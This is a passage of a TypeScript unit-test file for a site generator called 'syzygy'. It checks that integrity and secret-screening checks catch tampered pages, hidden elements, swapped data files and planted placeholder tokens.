    expect(validateCaptureRecord(capWithoutId).ok).toBe(false);

    const polWithoutId = { ...(fix.polaris as unknown as Record<string, unknown>) };
    delete polWithoutId['captureId'];
    expect(validateSurfaceRecord(polWithoutId, 'polaris').ok).toBe(false);

    // Missing surface captureId fails joinSite and Check 1
    writeJsonAtomic(path.join(dir, 'data', 'polaris.json'), polWithoutId);
    expect(joinSite(dir).ok).toBe(false);
    const missingSurfCapCheck = checkSite(dir);
    expect(missingSurfCapCheck.passed).toBe(false);
    expect(missingSurfCapCheck.checks.find((c) => c.id === 1)!.passed).toBe(false);

    // Restore polaris.json, then remove capture.captureId -> fails joinSite and Check 1
    writeJsonAtomic(path.join(dir, 'data', 'polaris.json'), fix.polaris);
    writeJsonAtomic(path.join(dir, 'data', 'capture.json'), capWithoutId);
    expect(joinSite(dir).ok).toBe(false);
    const missingCapCheck = checkSite(dir);
    expect(missingCapCheck.passed).toBe(false);
    expect(missingCapCheck.checks.find((c) => c.id === 1)!.passed).toBe(false);

    // Stale trajectory/index.html from an earlier captureId generation makes BOTH joinSite and diffSites treat gaps as unknown!
    const dirA = makeTempDir('syzygy-site-stale-a-');
    const dirB = makeTempDir('syzygy-site-stale-b-');
    makeValidSiteFixture(dirA);
    const fixB = makeValidSiteFixture(dirB, {
      capture: {
        contract: SITE_CONTRACT_VERSION,
        project: { name: 'demo-app', path: path.join(path.dirname(dirB), `${path.basename(dirB)}-subject`), kind: 'git' },
        revision: REV,
        uncommitted: 2,
        behindRemote: 0,
        capturedAt: '2026-12-26T10:00:00Z',
        captureId: 'gen-2-222222222222',
        madeBy: { tool: 'syzygy', provider: 'anthropic' },
      },
    });
    expect(detectSurfacePagesPresent(dirB, fixB.capture)).toEqual({
      polaris: true,
      orrery: true,
      trajectory: true,
    });
    // Replace trajectory/index.html in dirB with the stale gen-1 page from dirA!
    fs.copyFileSync(path.join(dirA, 'trajectory', 'index.html'), path.join(dirB, 'trajectory', 'index.html'));
    expect(detectSurfacePagesPresent(dirB, fixB.capture)).toEqual({
      polaris: true,
      orrery: true,
      trajectory: false,
    });
    const staleJoin = joinSite(dirB);
    expect(staleJoin.ok).toBe(true);
    if (staleJoin.ok) {
      expect(staleJoin.gaps.find((g) => g.key === 'goals-without-open-work')!.count).toBe('unknown');
      expect(staleJoin.gaps.find((g) => g.key === 'open-work-without-goals')!.count).toBe('unknown');
    }
    const staleDiff = diffSites(dirA, dirB);
    expect(staleDiff.ok).toBe(true);
    if (staleDiff.ok) {
      const gwow = staleDiff.gaps.find((g) => g.key === 'goals-without-open-work')!;
      expect(gwow.afterCount).toBe('unknown');
      expect(gwow.countDelta).toBe('unknown');
    }
    const staleCheck = checkSite(dirB);
    expect(staleCheck.passed).toBe(false);
    expect(staleCheck.checks.find((c) => c.id === 1)!.passed).toBe(false);
  });

  it('hardens Check 1/4/5/6 against missing assets/shell.html, missing stylesheet link, linked figure/svg hiding, @media/@supports non-false-positives, supplemental HTML secrets, hidden gap/headline descendants, and altered Overview headline (E4, E12, D1)', () => {
    // 1. Missing assets/shell.html fails Check 1 (E4)
    const noShellDir = makeTempDir('syzygy-site-noshell-');
    makeValidSiteFixture(noShellDir);
    fs.unlinkSync(path.join(noShellDir, 'assets', 'shell.html'));
    const noShellReport = checkSite(noShellDir);
    expect(noShellReport.passed).toBe(false);
    expect(noShellReport.checks.find((c) => c.id === 1)!.passed).toBe(false);
    expect(noShellReport.checks.find((c) => c.id === 1)!.failures.join('\n')).toContain('assets/shell.html');

    // 2. Missing stylesheet link on polaris/index.html fails Check 4 (D1)
    const noLinkCssDir = makeTempDir('syzygy-site-nocsslink-');
    makeValidSiteFixture(noLinkCssDir);
    const polPath = path.join(noLinkCssDir, 'polaris', 'index.html');
    writeFileAtomic(polPath, fs.readFileSync(polPath, 'utf8').replace(/<link rel="stylesheet"[^>]*>/u, ''));
    const noCssReport = checkSite(noLinkCssDir);
    expect(noCssReport.passed).toBe(false);
    expect(noCssReport.checks.find((c) => c.id === 4)!.passed).toBe(false);

    // 3. Linked assets/style.css hiding figure or svg fails Check 4 (D1, E12)
    for (const cssRule of ['figure { display: none; }', 'svg { display: none; }', 'figure:not(.keep) { transform: scale(0); }']) {
      const hideFigDir = makeTempDir('syzygy-site-hidefig-');
      makeValidSiteFixture(hideFigDir);
      fs.appendFileSync(path.join(hideFigDir, 'assets', 'style.css'), `\n${cssRule}\n`);
      const hideFigReport = checkSite(hideFigDir);
      expect(hideFigReport.passed, `expected ${cssRule} to fail checkSite`).toBe(false);
      expect(hideFigReport.checks.find((c) => c.id === 4)!.passed, `expected ${cssRule} to fail Check 4`).toBe(false);
    }

    // 4. @media print & @supports rules do NOT false-alarm Check 4 or Check 6!
    const mediaDir = makeTempDir('syzygy-site-media-');
    makeValidSiteFixture(mediaDir);
    fs.appendFileSync(
      path.join(mediaDir, 'assets', 'style.css'),
      '\n@media print { .entity { display: none; } figure { display: none; } svg { display: none; } }\n@supports (display: grid) { [data-gap] { visibility: hidden; } }\n',
    );
    const mediaReport = checkSite(mediaDir);
    expect(mediaReport.passed, mediaReport.checks.flatMap((c) => c.failures).join('\n')).toBe(true);

    // 5. Secret marker in supplemental HTML (polaris/explanation/index.html) fails Check 5 without echoing secret (E4)
    const suppSecretDir = makeTempDir('syzygy-site-supp-secret-');
    makeValidSiteFixture(suppSecretDir);
    const secretMarker = 'ghp_SupplementalHtmlSecretValue987654';
    writeFileAtomic(
      path.join(suppSecretDir, 'polaris', 'explanation', 'index.html'),
      `<!doctype html><html><body><p>Token: ${secretMarker}</p></body></html>\n`,
    );
    const suppReport = checkSite(suppSecretDir);
    expect(suppReport.passed).toBe(false);
    const suppC5 = suppReport.checks.find((c) => c.id === 5)!;
    expect(suppC5.passed).toBe(false);
    expect(suppC5.failures.join('\n')).toContain('polaris/explanation/index.html');
    expect(suppC5.failures.join('\n')).not.toContain(secretMarker);

    // 6. Hidden descendant <span> inside Trajectory [data-headline] fails Check 5 (E12)
    const hideHlDir = makeTempDir('syzygy-site-hidehl-');
    makeValidSiteFixture(hideHlDir);
    const trajPath = path.join(hideHlDir, 'trajectory', 'index.html');
    writeFileAtomic(
      trajPath,
      fs.readFileSync(trajPath, 'utf8').replace(
        'One active item serves reliable delivery; one ready item is unlinked.',
        '<span style="display:none">One active item serves reliable delivery; one ready item is unlinked.</span>',
      ),
    );
    const hideHlReport = checkSite(hideHlDir);
    expect(hideHlReport.passed).toBe(false);
    expect(hideHlReport.checks.find((c) => c.id === 5)!.passed).toBe(false);

    // 7. Hidden descendant <span hidden> wrapping gap count in index.html fails Check 6 (E12)
    const hideGapDir = makeTempDir('syzygy-site-hidegap-');
    makeValidSiteFixture(hideGapDir);
    const idxPath = path.join(hideGapDir, 'index.html');
    writeFileAtomic(
      idxPath,
      fs.readFileSync(idxPath, 'utf8').replace('<p class="gap-stat">1 / 2 ', '<p class="gap-stat"><span hidden>1</span> / 2 '),
    );
    const hideGapReport = checkSite(hideGapDir);
    expect(hideGapReport.passed).toBe(false);
    expect(hideGapReport.checks.find((c) => c.id === 6)!.passed).toBe(false);

    // 8. Replacing Overview [data-headline] text with "Everything is complete." fails Check 6 (E12)
    const altOverviewDir = makeTempDir('syzygy-site-altoverview-');
    const altFix = makeValidSiteFixture(altOverviewDir);
    const expectedFront = formatOverviewHeadline(computeGaps(altFix.polaris, altFix.orrery, altFix.trajectory));
    const altIdxPath = path.join(altOverviewDir, 'index.html');
    const origIdx = fs.readFileSync(altIdxPath, 'utf8');
    expect(origIdx).toContain(expectedFront.text);
    writeFileAtomic(altIdxPath, origIdx.replace(expectedFront.text, 'Everything is complete.'));
    const altReport = checkSite(altOverviewDir);
    expect(altReport.passed).toBe(false);
    const altC6 = altReport.checks.find((c) => c.id === 6)!;
    expect(altC6.passed).toBe(false);
    expect(altC6.failures.join('\n')).toContain('Overview headline');
  });

  it('enforces complete Polaris & Orrery evidence assessors and exposes complete/observed + unaligned/incomplete reasons on readSiblingSurface (Claude #4, Codex E5, R4-ENG-B1)', () => {
    const dir = makeTempDir('syzygy-site-assess-');
    const base = makeValidSiteFixture(dir);

    // 1. Polaris with an unreadable goal source alongside a read source -> incomplete -> unknown gaps
    const polarisUnreadable: SurfaceRecord = {
      ...base.polaris,
      sources: [
        { id: 'readme', locator: 'README.md', status: 'read' },
        { id: 'vision', locator: 'VISION.md', status: 'unreadable', reason: 'Symlink blob 120000.' },
      ],
    };
    const polAvail = assessPolarisEvidence(polarisUnreadable);
    expect(polAvail.kind).toBe('incomplete');
    if (polAvail.kind === 'incomplete') {
      expect(polAvail.reason).toContain('vision: unreadable');
    }
    const polGaps = computeGaps(polarisUnreadable, base.orrery, base.trajectory);
    expect(polGaps.every((g) => g.count === 'unknown')).toBe(true);

    // Polaris with superseded manifest fallback + withheld-* credential file + sec5-screening stays complete!
    const polarisWithBookkeeping: SurfaceRecord = {
      ...base.polaris,
      sources: [
        { id: 'readme', locator: 'README.md', status: 'read' },
        { id: 'package-json', locator: 'package.json', status: 'not-attempted', reason: 'Package-manifest fallback skipped because higher-authority prose declarations were extracted.' },
        { id: 'withheld-env', locator: '.env', status: 'withheld', reason: 'Credential-bearing path.' },
        { id: 'sec5-screening', locator: 'SEC-5 screening', status: 'withheld', reason: '1 field redacted.' },
      ],
    };
    expect(assessPolarisEvidence(polarisWithBookkeeping)).toEqual({ kind: 'complete' });

    // 2. Orrery partial folder walk (folder-tree: partial) -> incomplete -> unknown gaps
    const orreryPartialFolder: SurfaceRecord = {
      ...base.orrery,
      sources: [
        { id: 'folder-tree', locator: '/tmp/proj', status: 'partial', reason: '1 directory (apps/) could not be read.' },
      ],
      coverage: { shown: 3, total: null, rule: 'folder walk' },
    };
    const orrPartialAvail = assessOrreryEvidence(orreryPartialFolder);
    expect(orrPartialAvail.kind).toBe('incomplete');
    if (orrPartialAvail.kind === 'incomplete') {
      expect(orrPartialAvail.reason).toContain('folder-tree: partial');
    }
    const orrGaps = computeGaps(base.polaris, orreryPartialFolder, base.trajectory);
    expect(orrGaps.find((g) => g.key === 'goals-without-parts')!.count).toBe('unknown');
    expect(orrGaps.find((g) => g.key === 'parts-without-goals')!.count).toBe('unknown');
    expect(orrGaps.find((g) => g.key === 'parts-without-goals')!.total).toBe('unknown');

    // Orrery with credential-paths + sec5-screening stays complete!
    const orreryWithCredPaths: SurfaceRecord = {
      ...base.orrery,
      sources: [
        { id: 'git-tree', locator: 'git ls-tree', status: 'read' },
        { id: 'credential-paths', locator: 'credential-bearing paths', status: 'withheld', reason: '1 .env withheld.' },
        { id: 'sec5-screening', locator: 'SEC-5 screening', status: 'withheld', reason: '1 role withheld.' },
      ],
    };
    expect(assessOrreryEvidence(orreryWithCredPaths)).toEqual({ kind: 'complete' });

    // 3. readSiblingSurface & formatSiblingUnavailableReason handle incomplete AND unaligned truthfully while preserving record for Check 3 parity
    writeJsonAtomic(path.join(dir, 'data', 'polaris.json'), polarisUnreadable);
    const polSib = readSiblingSurface(dir, 'polaris', base.capture);
    expect(polSib.complete).toBe(false);
    expect(polSib.observed).toBe(false);
    expect(polSib.record).not.toBeNull();
    expect(polSib.availability?.kind).toBe('incomplete');
    expect(formatSiblingUnavailableReason('Polaris', polSib)).toContain('vision: unreadable');

    const orreryUnaligned: SurfaceRecord = {
      ...base.orrery,
      headline: { text: 'Unaligned snapshot.', label: 'unknown', reason: 'Snapshot revision mismatch.' },
      sources: [{ id: 'orrery-snapshot', locator: 'snap.json', status: 'partial', reason: 'Snapshot revision mismatch.' }],
    };
    writeJsonAtomic(path.join(dir, 'data', 'orrery.json'), orreryUnaligned);
    const orrSib = readSiblingSurface(dir, 'orrery', base.capture);
    expect(orrSib.complete).toBe(false);
    expect(orrSib.observed).toBe(false);
    expect(orrSib.record).not.toBeNull();
    expect(orrSib.availability?.kind).toBe('unaligned');
    expect(formatSiblingUnavailableReason('Orrery', orrSib)).toContain('Snapshot revision mismatch');

    // Polaris page rendered against unaligned Orrery still renders existing realizes link alongside unknown disclosure!
    writeJsonAtomic(path.join(dir, 'data', 'polaris.json'), base.polaris);
    const polPageRes = renderPolarisPage(dir);
    expect(polPageRes.ok).toBe(true);
    if (polPageRes.ok) {
      const polHtml = fs.readFileSync(polPageRes.pagePath, 'utf8');
      expect(polHtml).toContain('data-link="part:packages/core realizes goal:reliable-delivery"');
      expect(polHtml).toContain('Snapshot revision mismatch');
    }
  });
});

describe('Post-Round-5 Worker A blocker repairs: Polaris assessor, canonical-path captureId, unified exact .meta-bar freshness, Check 4 figure+table, Check 5 JS SEC-5, Check 6 gap share parity', () => {
  it('keeps assessPolarisEvidence complete and Overview gaps numeric on 100%-read purpose-less repos or headline-only SEC-5 redactions (agy R5-ENG-B1, Codex E2)', () => {
    const dir = makeTempDir('syzygy-site-r5-polaris-assess-');
    const base = makeValidSiteFixture(dir);

    // 1. 100%-read repo with active goals and NO overall purpose paragraph -> headline.label === 'unknown' MUST still be complete!
    const purposeLessPolaris: SurfaceRecord = {
      ...base.polaris,
      headline: {
        text: 'No overall purpose statement was found in the inspected goal documents.',
        label: 'unknown',
        reason: 'No overall purpose paragraph was found.',
      },
      sources: [
        { id: 'readme', locator: 'README.md', status: 'read' },
        { id: 'roadmap', locator: 'ROADMAP.md', status: 'absent', reason: 'No roadmap file at this revision.' },
      ],
      coverage: { shown: 4, total: 4, rule: 'all declared goals in README.md' },
      entities: base.polaris.entities.filter((e) => e.id !== 'goal:purpose'),
      links: [],
    };
    expect(assessPolarisEvidence(purposeLessPolaris)).toEqual({ kind: 'complete' });
    const purposeLessGaps = computeGaps(purposeLessPolaris, base.orrery, base.trajectory);
    expect(purposeLessGaps.map((g) => [g.key, g.count, g.total])).toEqual([
      ['goals-without-parts', 1, 2],
      ['goals-without-open-work', 1, 2],
      ['parts-without-goals', 1, 2],
      ['open-work-without-goals', 1, 2],
    ]);

    // 2. Repo whose purpose headline alone hit SEC-5 (bookkeeping sec5-screening: withheld, all goal sources read) stays complete!
    const headlineRedactedPolaris: SurfaceRecord = {
      ...purposeLessPolaris,
      headline: {
        text: 'Overall purpose withheld under SEC-5.',
        label: 'unknown',
        reason: 'Headline text matched SEC-5 secret screening.',
      },
      sources: [
        ...purposeLessPolaris.sources,
        { id: 'sec5-screening', locator: 'SEC-5 screening', status: 'withheld', reason: '1 headline field redacted.' },
      ],
    };
    expect(assessPolarisEvidence(headlineRedactedPolaris)).toEqual({ kind: 'complete' });

    // readSiblingSurface exposes complete: true and record !== null for purpose-less Polaris!
    writeJsonAtomic(path.join(dir, 'data', 'polaris.json'), purposeLessPolaris);
    const sibComplete = readSiblingSurface(dir, 'polaris', base.capture);
    expect(sibComplete.status).toBe('ok');
    expect(sibComplete.complete).toBe(true);
    expect(sibComplete.observed).toBe(true);
    expect(sibComplete.record).not.toBeNull();
    expect(sibComplete.availability).toEqual({ kind: 'complete' });

    // 3. Genuinely incomplete goal source OR null coverage.total STILL returns incomplete and unknown gaps!
    const nullTotalPolaris: SurfaceRecord = {
      ...purposeLessPolaris,
      coverage: { shown: 4, total: null, rule: 'partial read' },
    };
    expect(assessPolarisEvidence(nullTotalPolaris).kind).toBe('incomplete');
    expect(computeGaps(nullTotalPolaris, base.orrery, base.trajectory).every((g) => g.count === 'unknown')).toBe(true);

    const unreadableSourcePolaris: SurfaceRecord = {
      ...purposeLessPolaris,
      sources: [
        { id: 'readme', locator: 'README.md', status: 'read' },
        { id: 'vision', locator: 'VISION.md', status: 'unreadable', reason: 'Invalid UTF-8.' },
      ],
    };
    expect(assessPolarisEvidence(unreadableSourcePolaris).kind).toBe('incomplete');
    writeJsonAtomic(path.join(dir, 'data', 'polaris.json'), unreadableSourcePolaris);
    const sibIncomplete = readSiblingSurface(dir, 'polaris', base.capture);
    expect(sibIncomplete.status).toBe('ok');
    expect(sibIncomplete.complete).toBe(false);
    expect(sibIncomplete.record).not.toBeNull();
    expect(sibIncomplete.availability?.kind).toBe('incomplete');
  });

  it('binds captureId to canonicalProjectPath without exposing the path, rejecting cross-project orrery.json swaps at the same timestamp (Codex E6)', async () => {
    const scratch = makeTempDir('syzygy-site-r5-capid-path-');
    const projA = path.join(scratch, 'folder-alpha');
    const projB = path.join(scratch, 'folder-beta');
    const outA = path.join(scratch, 'site-a');
    const outB = path.join(scratch, 'site-b');
    writeFileAtomic(path.join(projA, 'README.md'), '# Alpha\n');
    writeFileAtomic(path.join(projB, 'README.md'), '# Beta\n');

    const fixedNow = (): string => '2026-12-27T15:00:00Z';
    const launchA = await launchSite({ project: projA, out: outA, allowFolder: true, now: fixedNow });
    const launchB = await launchSite({ project: projB, out: outB, allowFolder: true, now: fixedNow });
    expect(launchA.ok).toBe(true);
    expect(launchB.ok).toBe(true);
    if (!launchA.ok || !launchB.ok) return;

    expect(launchA.capture.captureId).toMatch(/^gen-1-[0-9a-f]{12}$/u);
    expect(launchB.capture.captureId).toMatch(/^gen-1-[0-9a-f]{12}$/u);
    expect(launchA.capture.captureId).not.toBe(launchB.capture.captureId);
    expect(launchA.capture.captureId).not.toContain('folder-alpha');
    expect(launchB.capture.captureId).not.toContain('folder-beta');

    // Materialize full valid folder sites for both projects using their launched captures.
    makeValidSiteFixture(outA, { capture: launchA.capture });
    makeValidSiteFixture(outB, { capture: launchB.capture });
    expect(checkSite(outA).passed).toBe(true);
    expect(checkSite(outB).passed).toBe(true);

    // Swap outA's data/orrery.json into outB -> MUST fail sibling load, joinSite, and Check 1!
    fs.copyFileSync(path.join(outA, 'data', 'orrery.json'), path.join(outB, 'data', 'orrery.json'));
    const swappedSib = readSiblingSurface(outB, 'orrery', launchB.capture);
    expect(swappedSib.status).toBe('capture-mismatch');
    expect(swappedSib.record).toBeNull();
    expect(joinSite(outB).ok).toBe(false);
    const swappedCheck = checkSite(outB);
    expect(swappedCheck.passed).toBe(false);
    expect(swappedCheck.checks.find((c) => c.id === 1)!.passed).toBe(false);
  });

  it('unifies exact visible .meta-bar freshness with supplementary linked stylesheets and exact delimited tokens across Check 1, Join, and Diff (Codex E7)', () => {
    // 1. Removing .meta-bar class while keeping text in <header class="site-header-meta"> fails Check 1, detectSurfacePagesPresent, Join, and Diff!
    const dirA = makeTempDir('syzygy-site-r5-metabar-a-');
    const dirB = makeTempDir('syzygy-site-r5-metabar-b-');
    makeValidSiteFixture(dirA);
    const fixB = makeValidSiteFixture(dirB);
    const polPathB = path.join(dirB, 'polaris', 'index.html');
    const noMetaBarHtml = fs.readFileSync(polPathB, 'utf8').replace('<div class="meta-bar">', '<div>');
    writeFileAtomic(polPathB, noMetaBarHtml);

    expect(verifyHeaderMetaFreshness(dirB, noMetaBarHtml, fixB.capture, { pageRel: 'polaris/index.html' }).ok).toBe(false);
    expect(detectSurfacePagesPresent(dirB, fixB.capture)).toEqual({
      polaris: false,
      orrery: true,
      trajectory: true,
    });
    const joinNoClass = joinSite(dirB);
    expect(joinNoClass.ok).toBe(true);
    if (joinNoClass.ok) {
      expect(joinNoClass.gaps.every((g) => g.count === 'unknown')).toBe(true);
    }
    const diffNoClass = diffSites(dirA, dirB);
    expect(diffNoClass.ok).toBe(true);
    if (diffNoClass.ok) {
      expect(diffNoClass.gaps.every((g) => g.afterCount === 'unknown' && g.countDelta === 'unknown')).toBe(true);
    }
    const checkNoClass = checkSite(dirB);
    expect(checkNoClass.passed).toBe(false);
    expect(checkNoClass.checks.find((c) => c.id === 1)!.passed).toBe(false);

    // 2. Hiding .meta-bar via a supplementary linked local stylesheet makes detectSurfacePagesPresent false AND Check 1 fail!
    const suppCssDir = makeTempDir('syzygy-site-r5-suppcss-');
    const suppFix = makeValidSiteFixture(suppCssDir);
    writeFileAtomic(path.join(suppCssDir, 'orrery', 'extra.css'), '.meta-bar { display: none; }\n');
    const orrPath = path.join(suppCssDir, 'orrery', 'index.html');
    const orrWithExtraCss = fs
      .readFileSync(orrPath, 'utf8')
      .replace('</head>', '  <link rel="stylesheet" href="extra.css">\n</head>');
    writeFileAtomic(orrPath, orrWithExtraCss);

    expect(verifyHeaderMetaFreshness(suppCssDir, orrWithExtraCss, suppFix.capture, { pageRel: 'orrery/index.html' }).ok).toBe(false);
    expect(detectSurfacePagesPresent(suppCssDir, suppFix.capture)).toEqual({
      polaris: true,
      orrery: false,
      trajectory: true,
    });
    const suppJoin = joinSite(suppCssDir);
    expect(suppJoin.ok).toBe(true);
    if (suppJoin.ok) {
      expect(suppJoin.gaps.find((g) => g.key === 'goals-without-parts')!.count).toBe('unknown');
      expect(suppJoin.gaps.find((g) => g.key === 'parts-without-goals')!.count).toBe('unknown');
    }
    const suppCheck = checkSite(suppCssDir);
    expect(suppCheck.passed).toBe(false);
    expect(suppCheck.checks.find((c) => c.id === 1)!.passed).toBe(false);

    // 3. Exact delimited token matching: appending "old" to captureId, capturedAt, or short revision fails BOTH detectSurfacePagesPresent AND Check 1!
    for (const tokenCase of [
      { name: 'captureId suffix', find: TEST_CAPTURE_ID, replace: `${TEST_CAPTURE_ID}old` },
      { name: 'capturedAt suffix', find: '2026-12-26T10:00:00Z', replace: '2026-12-26T10:00:00Zold' },
      { name: 'revision prefix suffix', find: REV.slice(0, 12), replace: `${REV.slice(0, 12)}old` },
    ]) {
      const tokDir = makeTempDir('syzygy-site-r5-token-');
      const tokFix = makeValidSiteFixture(tokDir);
      const trajPath = path.join(tokDir, 'trajectory', 'index.html');
      const mutated = fs.readFileSync(trajPath, 'utf8').replaceAll(tokenCase.find, tokenCase.replace);
      writeFileAtomic(trajPath, mutated);
      expect(
        detectSurfacePagesPresent(tokDir, tokFix.capture).trajectory,
        `${tokenCase.name} must fail detectSurfacePagesPresent`,
      ).toBe(false);
      const tokCheck = checkSite(tokDir);
      expect(tokCheck.passed, `${tokenCase.name} must fail checkSite`).toBe(false);
      expect(tokCheck.checks.find((c) => c.id === 1)!.passed, `${tokenCase.name} must fail Check 1`).toBe(false);
    }
  });

  it('requires at least one visible <figure> containing a visible <svg> AND one visible <table> on every surface page in Check 4 (Codex D1)', () => {
    for (const surface of ['polaris', 'orrery', 'trajectory'] as const) {
      // Removing <svg> from the surface page fails Check 4!
      const noSvgDir = makeTempDir(`syzygy-site-r5-nosvg-${surface}-`);
      makeValidSiteFixture(noSvgDir);
      const noSvgPath = path.join(noSvgDir, surface, 'index.html');
      writeFileAtomic(noSvgPath, fs.readFileSync(noSvgPath, 'utf8').replace(/<svg\b[\s\S]*?<\/svg>/u, ''));
      const noSvgCheck = checkSite(noSvgDir);
      expect(noSvgCheck.passed, `removing <svg> on ${surface} must fail checkSite`).toBe(false);
      expect(noSvgCheck.checks.find((c) => c.id === 4)!.passed, `removing <svg> on ${surface} must fail Check 4`).toBe(false);

      // Bare <svg> outside <figure> fails Check 4!
      const bareSvgDir = makeTempDir(`syzygy-site-r5-baresvg-${surface}-`);
      makeValidSiteFixture(bareSvgDir);
      const bareSvgPath = path.join(bareSvgDir, surface, 'index.html');
      writeFileAtomic(
        bareSvgPath,
        fs.readFileSync(bareSvgPath, 'utf8').replace(/<\/?figure>/gu, ''),
      );
      const bareSvgCheck = checkSite(bareSvgDir);
      expect(bareSvgCheck.passed, `bare <svg> outside <figure> on ${surface} must fail checkSite`).toBe(false);
      expect(bareSvgCheck.checks.find((c) => c.id === 4)!.passed).toBe(false);

      // Removing all <table> elements from the surface page fails Check 4!
      const noTableDir = makeTempDir(`syzygy-site-r5-notable-${surface}-`);
      makeValidSiteFixture(noTableDir);
      const noTablePath = path.join(noTableDir, surface, 'index.html');
      writeFileAtomic(noTablePath, fs.readFileSync(noTablePath, 'utf8').replace(/<table\b[\s\S]*?<\/table>/gu, ''));
      const noTableCheck = checkSite(noTableDir);
      expect(noTableCheck.passed, `removing <table> on ${surface} must fail checkSite`).toBe(false);
      expect(noTableCheck.checks.find((c) => c.id === 4)!.passed, `removing <table> on ${surface} must fail Check 4`).toBe(false);

      // Hiding all <table> elements via CSS fails Check 4!
      const hideTableDir = makeTempDir(`syzygy-site-r5-hidetable-${surface}-`);
      makeValidSiteFixture(hideTableDir);
      const hideTablePath = path.join(hideTableDir, surface, 'index.html');
      writeFileAtomic(
        hideTablePath,
        fs.readFileSync(hideTablePath, 'utf8').replace('</head>', '<style>table { display: none; }</style></head>'),
      );
      const hideTableCheck = checkSite(hideTableDir);
      expect(hideTableCheck.passed, `CSS-hidden <table> on ${surface} must fail checkSite`).toBe(false);
      expect(hideTableCheck.checks.find((c) => c.id === 4)!.passed).toBe(false);
    }
  });

  it('screens supplemental .js/.mjs/.cjs files under SEC-5 in Check 5 without echoing secret bytes (agy R5-ENG-A1, Codex E11)', () => {
    const secret = 'ghp_SupplementalScriptSecretValue456789';
    for (const rel of ['orrery/helper.js', 'polaris/extra.mjs', 'trajectory/util.cjs'] as const) {
      const dir = makeTempDir('syzygy-site-r5-js-sec5-');
      makeValidSiteFixture(dir);
      writeFileAtomic(path.join(dir, rel), `export const label = "${secret}";\n`);
      const report = checkSite(dir);
      expect(report.passed, `secret in ${rel} must fail checkSite`).toBe(false);
      const c5 = report.checks.find((c) => c.id === 5)!;
      expect(c5.passed, `secret in ${rel} must fail Check 5`).toBe(false);
      expect(c5.failures.join('\n')).toContain(rel);
      expect(c5.failures.join('\n')).not.toContain(secret);
      // Confirm Check 7 stays clean (pure SEC-5 catch, not network load!)
      expect(report.checks.find((c) => c.id === 7)!.passed).toBe(true);
    }
  });

  it('enforces exact gap-card percentage share parity in Check 6 via formatGapSharePercent (Codex W3)', () => {
    expect(formatGapSharePercent({ count: 1, total: 1, share: 1 })).toBe('100%');
    expect(formatGapSharePercent({ count: 1, total: 2, share: 0.5 })).toBe('50%');
    expect(formatGapSharePercent({ count: 0, total: 2, share: 0 })).toBe('0%');
    expect(formatGapSharePercent({ count: 0, total: 0, share: 0 })).toBeNull();
    expect(formatGapSharePercent({ count: 'unknown', total: 2, share: null })).toBeNull();

    // 1. Mutating (100%) to (2%) while keeping 1 / 1 MUST fail Check 6!
    const fullGapDir = makeTempDir('syzygy-site-r5-pct-100-');
    const fullBase = makeValidSiteFixture(fullGapDir, {
      orrery: {
        contract: SITE_CONTRACT_VERSION,
        surface: 'orrery',
        revision: REV,
        captureId: TEST_CAPTURE_ID,
        headline: { text: 'One unlinked package.', label: 'observed', sources: ['tree'] },
        sources: [{ id: 'tree', locator: 'git ls-tree', status: 'read' }],
        coverage: { shown: 1, total: 1, rule: 'all parts' },
        entities: [
          {
            id: 'part:packages/core',
            title: 'Core relay library',
            label: 'observed',
            sources: ['tree'],
            facts: { kind: 'package', role: 'Core', files: 1, lines: 50 },
          },
        ],
        links: [],
        disagreements: [],
        unknowns: [],
      },
      trajectory: {
        contract: SITE_CONTRACT_VERSION,
        surface: 'trajectory',
        revision: REV,
        captureId: TEST_CAPTURE_ID,
        headline: { text: 'One open task.', label: 'observed', sources: ['issues'] },
        sources: [{ id: 'issues', locator: 'GitHub issues', status: 'read', readAt: '2026-12-26T10:01:00Z' }],
        coverage: { shown: 1, total: 1, rule: 'all open' },
        entities: [
          {
            id: 'work:gh/1',
            title: 'Unlinked task',
            label: 'observed',
            sources: ['issues#1'],
            facts: { state: 'active' },
          },
        ],
        links: [],
        disagreements: [],
        unknowns: [],
      },
    });
    expect(fullBase.orrery.entities).toHaveLength(1);
    expect(checkSite(fullGapDir).passed).toBe(true);

    const idxFullPath = path.join(fullGapDir, 'index.html');
    const origFullHtml = fs.readFileSync(idxFullPath, 'utf8');
    expect(origFullHtml).toContain('1 / 1 <span class="gap-share">(100%)</span>');
    writeFileAtomic(idxFullPath, origFullHtml.replace('1 / 1 <span class="gap-share">(100%)</span>', '1 / 1 <span class="gap-share">(2%)</span>'));
    const mutatedPctCheck = checkSite(fullGapDir);
    expect(mutatedPctCheck.passed).toBe(false);
    const mutatedC6 = mutatedPctCheck.checks.find((c) => c.id === 6)!;
    expect(mutatedC6.passed).toBe(false);
    expect(mutatedC6.failures.join('\n')).toContain('100%');

    // 2. Non-digit boundary check: mutating 0 / 2 (0%) to 0 / 2 (100%) MUST fail Check 6 (100% must NOT substring-match 0%)!
    const zeroGapDir = makeTempDir('syzygy-site-r5-pct-0-');
    const zeroBase = makeValidSiteFixture(zeroGapDir);
    const linkedOrrery: SurfaceRecord = {
      ...zeroBase.orrery,
      links: [
        ...zeroBase.orrery.links,
        { from: 'part:apps/cli', relation: 'realizes', to: 'goal:fast-recovery', label: 'observed', sources: ['tree'] },
      ],
    };
    makeValidSiteFixture(zeroGapDir, { orrery: linkedOrrery });
    expect(checkSite(zeroGapDir).passed).toBe(true);
    const idxZeroPath = path.join(zeroGapDir, 'index.html');
    const origZeroHtml = fs.readFileSync(idxZeroPath, 'utf8');
    expect(origZeroHtml).toContain('0 / 2 <span class="gap-share">(0%)</span>');
    writeFileAtomic(idxZeroPath, origZeroHtml.replace('0 / 2 <span class="gap-share">(0%)</span>', '0 / 2 <span class="gap-share">(100%)</span>'));
    const zeroMutCheck = checkSite(zeroGapDir);
    expect(zeroMutCheck.passed).toBe(false);
    expect(zeroMutCheck.checks.find((c) => c.id === 6)!.passed).toBe(false);

    // 3. CSS-hiding .gap-share while keeping count/total visible MUST fail Check 6!
    const hideShareDir = makeTempDir('syzygy-site-r5-pct-hide-');
    makeValidSiteFixture(hideShareDir);
    fs.appendFileSync(path.join(hideShareDir, 'assets', 'style.css'), '\n.gap-share { display: none; }\n');
    const hideShareCheck = checkSite(hideShareDir);
    expect(hideShareCheck.passed).toBe(false);
    expect(hideShareCheck.checks.find((c) => c.id === 6)!.passed).toBe(false);
  });
});

describe('Interactive companion views wiring, symlink containment, meta-bar tooltip, and surgical Check 7 rules', () => {
  it('detects contained companion views, renders shell nav strip + Overview CTAs + surface banners, omits when absent, refuses escaping symlinks, and adds SEC-5 tooltip on uncommitted:null', () => {
